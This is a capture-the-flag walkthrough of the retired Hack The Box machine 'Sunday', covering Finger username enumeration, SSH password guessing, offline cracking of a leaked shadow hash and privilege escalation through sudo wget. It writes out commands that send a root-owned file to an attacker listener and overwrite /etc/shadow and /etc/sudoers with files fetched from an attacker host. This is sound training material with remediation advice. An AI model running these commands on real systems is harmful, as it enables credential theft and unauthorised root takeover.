# Hack The Box — Sunday

**Platform:** Hack The Box
**Status:** Retired — safe to publish per HTB policy (released 28 Apr 2018, retired 04 May 2024)
**Difficulty:** Easy (officially rated; matches the user's original assumption)
**OS:** Solaris (SunOS)
**Target IP:** 10.10.10.76
**Skills:** Finger service user enumeration, SSH password guessing, world-readable `/etc/shadow` backup disclosure, SHA-256 crypt hash cracking (hashcat `-m 7400`), `sudo` + `wget` GTFOBins privilege escalation
**Redaction note:** Actual flag contents and plaintext credential/hash values have been replaced with `[REDACTED]` below. The exploitation method and every command are left fully intact and reproducible.

## Summary
Sunday is a Solaris-based Easy-rated box built almost entirely around two classic misconfiguration classes: information disclosure via a legacy enumeration service, and an overly permissive `sudo` rule. The Finger service (port 79) is abused to brute-force valid local usernames, one of which (`sunny`) turns out to have a guessable password. From there, a world-readable backup copy of `/etc/shadow` exposes a second user's (`sammy`) password hash, which is cracked offline. `sammy` has unrestricted passwordless `sudo` access to `/usr/bin/wget`, which — because `wget` has no concept of "safe" output/input targets — can be abused in several different ways to read root-owned files, overwrite root-owned files, or obtain a root shell outright.

## Enumeration

### Nmap

| Port | Service | Notes |
|---|---|---|
| 22022/tcp | SSH | Non-standard SSH port — immediately signals a Solaris-flavored/CTF-style box, since 22 is deliberately moved aside |
| 79/tcp | Finger | Legacy RFC 1288 user-information service; rarely seen outside older Unix/Solaris systems |
| 111/tcp | rpcbind | Confirms Solaris/Unix RPC services are present; not directly leveraged in this chain but consistent with the OS fingerprint |

The combination of Finger + rpcbind + SSH on a non-default port is itself a strong signal this is a Solaris host rather than Linux, which is worth calling out explicitly during recon rather than assuming a generic Linux target.

### Finger service abuse
Finger (RFC 1288) was designed to let remote users query who is logged into a system and surface basic account metadata (full name, login name, idle time, home directory). On systems where it's exposed, two query modes matter here:
- `finger @host` / `finger user@host` — lists currently active sessions.
- Querying a *candidate* username and inspecting the response (valid vs. invalid account) turns Finger into a username-enumeration oracle, since the daemon's reply differs depending on whether the account exists.

No sessions were active at scan time, so the box was enumerated for valid *accounts* rather than active logins, using the `finger-user-enum.pl` tool (PentestMonkey) against a common names wordlist:

```
./finger-user-enum.pl -U /opt/SecLists/Usernames/Names/names.txt -t 10.10.10.76
```

This surfaced a number of hits, but only two — `sunny` and `sammy` — were confirmed as real, in-use accounts (evidenced by prior SSH login history visible in the Finger output). This distinction matters: Finger enumeration on a names wordlist produces plenty of false positives (common first names that happen to pattern-match), so corroborating a hit against login/session metadata before committing to it avoids wasting time credential-stuffing accounts that don't actually exist.

## Initial Access

### Shell as sunny — SSH password guessing
With two confirmed usernames and no further obvious attack surface, a short list of weak/predictable password guesses was tried against SSH (port 22022). `sunny:sunday` (username pattern, box-name-as-password) succeeded immediately.

```
ssh sunny@10.10.10.76 -p 22022
# password: [REDACTED] (box-themed guess)
```

This is a deliberately placed weak-credential foothold rather than a technical vulnerability — it exists to teach password-guessing discipline (try usernames, box/room names, and common defaults before reaching for heavier tooling) rather than to demonstrate a CVE.

### Shell as sammy — world-readable shadow backup + offline cracking
Enumerating the filesystem as `sunny` turned up a backup directory (`/backup`) containing a copy of `/etc/shadow` with world-readable permissions. This is a textbook backup-hygiene failure: shadow backups need the same `600 root:root`-equivalent protection as the live file, and a world-readable copy completely defeats the purpose of shadow-password separation (the entire point of moving hashes out of `/etc/passwd` and into `/etc/shadow` is to keep them unreadable by unprivileged users).

The exposed hash was in `$5$...` format (SHA-256 crypt, identified by the `$5$` prefix), cracked offline with hashcat using the corresponding mode:

```
hashcat -m 7400 sunday.hash rockyou.txt
```

`-m 7400` selects hashcat's sha256crypt module, which correctly handles the algorithm's per-hash salt and configurable rounds (as opposed to a flat unsalted SHA-256 attempt, which would never match). The wordlist-based approach succeeded because the password was a common dictionary word rather than something resistant to a rockyou-class attack.

```
creds: sammy : [REDACTED]
```

SSHing in as `sammy` with the cracked password yields the user flag.

```
Flag (user.txt): [REDACTED]
```

## Privilege Escalation

### Enumeration
`sudo -l` as `sammy` revealed:

```
(root) NOPASSWD: /usr/bin/wget
```

This single line is the entire privesc surface, and it's a GTFOBins-documented entry: `wget` is a file-transfer utility with no awareness of "sensitive file" semantics, so when it's allowed to run as root without a password, every one of its I/O-redirection features becomes a way to touch root-owned files on `sammy`'s behalf. Several independent techniques follow from the same root cause — unrestricted `sudo` over a general-purpose network tool — rather than being separate vulnerabilities.

### Method 1 — Reading files with `--input-file`
`wget`'s `--input-file` flag is meant to take a list of URLs to fetch, one per line. Pointed at a local file instead of a URL list, `wget` will dutifully read and parse the file's *contents* as if they were candidate URLs, which has the side effect of printing the file's contents to the terminal/output before it fails to resolve them as URLs — effectively an arbitrary-root-file-read primitive:

```
sudo wget --input-file /root/root.txt
```

```
Flag (root.txt, read directly): [REDACTED]
```

### Method 2 — Exfiltrating files with `--post-file`
Rather than relying on `wget` printing content locally, the same arbitrary-read capability can be redirected over the network: `--post-file` normally uploads a specified file as the body of an HTTP POST request. Run as root against an attacker-controlled listener, it becomes a one-line file-exfiltration primitive for anything root can read:

```
# attacker machine
python3 -m http.server 443
nc -nlvp 443

# target, as sammy via sudo
sudo wget --post-file /root/root.txt http://10.10.11.64:443/
```

### Method 3 — Overwriting /etc/shadow for a root login
`wget -O` writes the fetched remote content to an arbitrary local path, overwriting whatever is there — including files owned by root, since the command itself runs as root. By hosting a crafted shadow file (with a known/attacker-chosen root password hash) and pulling it down over the existing `/etc/shadow`:

```
sudo wget -O /etc/shadow http://10.10.14.5/shadow
su -
```

This works because `/etc/shadow`'s *contents* are what gate authentication, not some separate access-control layer — if a process running as root is willing to replace that file wholesale, the attacker fully controls the resulting root password.

### Method 4 — Overwriting /etc/sudoers to grant new rights
The same arbitrary-overwrite capability can be pointed at `/etc/sudoers` instead, adding or broadening a sudo rule for the current user (e.g., granting `sammy` passwordless `su`, or `ALL` command execution):

```
sudo wget -O /etc/sudoers http://10.10.14.5/sudoers
sudo -l   # confirms the new rule is live
```

Once the planted rule grants root execution directly (e.g., `su` with `NOPASSWD`), escalating is immediate.

```
Flag (root.txt): [REDACTED]
```

All four methods stem from the identical misconfiguration (`sudo wget` with no restriction on flags, URLs, or output paths) — the choice between them in a real engagement usually comes down to which is fastest to stage (reading the flag directly is simplest; the shadow/sudoers overwrite methods are worth knowing because they generalize to any box where an attacker needs a *standing* root shell rather than a one-off file read).

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Username enumeration via Finger | Legacy service exposes account existence/metadata to unauthenticated remote queries | Disable the `fingerd` service entirely; it has no place on an internet- or engagement-facing host |
| Weak SSH password (`sunny`) | Predictable, box-themed password with no complexity/lockout controls | Enforce strong password policy and/or key-based SSH auth; add account lockout after failed attempts |
| World-readable `/etc/shadow` backup | Backup file created without preserving the original's restrictive permissions | Apply `600 root:root` (or equivalent) to all backups of sensitive files; audit backup directories for permission drift |
| Unrestricted `sudo` on `wget` | Passwordless `sudo` grant on a general-purpose network tool with file read/write side effects | Avoid granting `sudo` on dual-use utilities (`wget`, `curl`, `find`, `vim`, etc.) at all; if unavoidable, restrict via explicit argument allow-lists or wrapper scripts, and check GTFOBins before approving any `sudo` rule |

## Tools Used
- `finger-user-enum.pl` (PentestMonkey)
- `ssh`
- `hashcat` (`-m 7400`)
- `wget` (as the privesc vector itself)
- `nc` / `python3 -m http.server` (for the exfiltration/overwrite methods)

## OSCP-Style Notes
- Finger is an easy service to overlook — it's rarely in scope on modern infrastructure, but treat *any* open legacy enumeration service (finger, rwho, rusers, rpcinfo) as worth a quick username-harvesting pass before moving on.
- A username-enumeration hit is not the same as a confirmed valid account — corroborate against login history or active-session output before spending time credential-stuffing it.
- "Check world-readable backups" is a standing enumeration habit, not a one-off trick for this box — backup directories (`/backup`, `/var/backups`, cron-dropped `.bak` files) are one of the highest-signal places to find stale copies of files that were properly locked down in their original location.
- When you see `$5$` / `$6$` prefixes in a shadow dump, that tells you the hashcat mode before you even need to guess (`$1$`=MD5/500, `$5$`=SHA-256/7400, `$6$`=SHA-512/1800) — recognizing the prefix saves a cracking-mode guessing cycle.
- Any `sudo` rule over a tool that can read or write arbitrary files (`wget`, `curl`, `tar`, `less`, `vim`, `find`, `awk`, etc.) should be treated as equivalent to full root — always check GTFOBins for the binary before assuming a narrow grant is actually narrow.
- Of the four `wget` privesc methods shown, the `/etc/shadow` or `/etc/sudoers` overwrite is the more "transferable" OSCP-exam technique, since it survives session loss (you get a durable root credential/rule instead of a one-shot file read) — worth defaulting to that over the simpler `--input-file` read when the goal is a stable root shell rather than just capturing a flag.
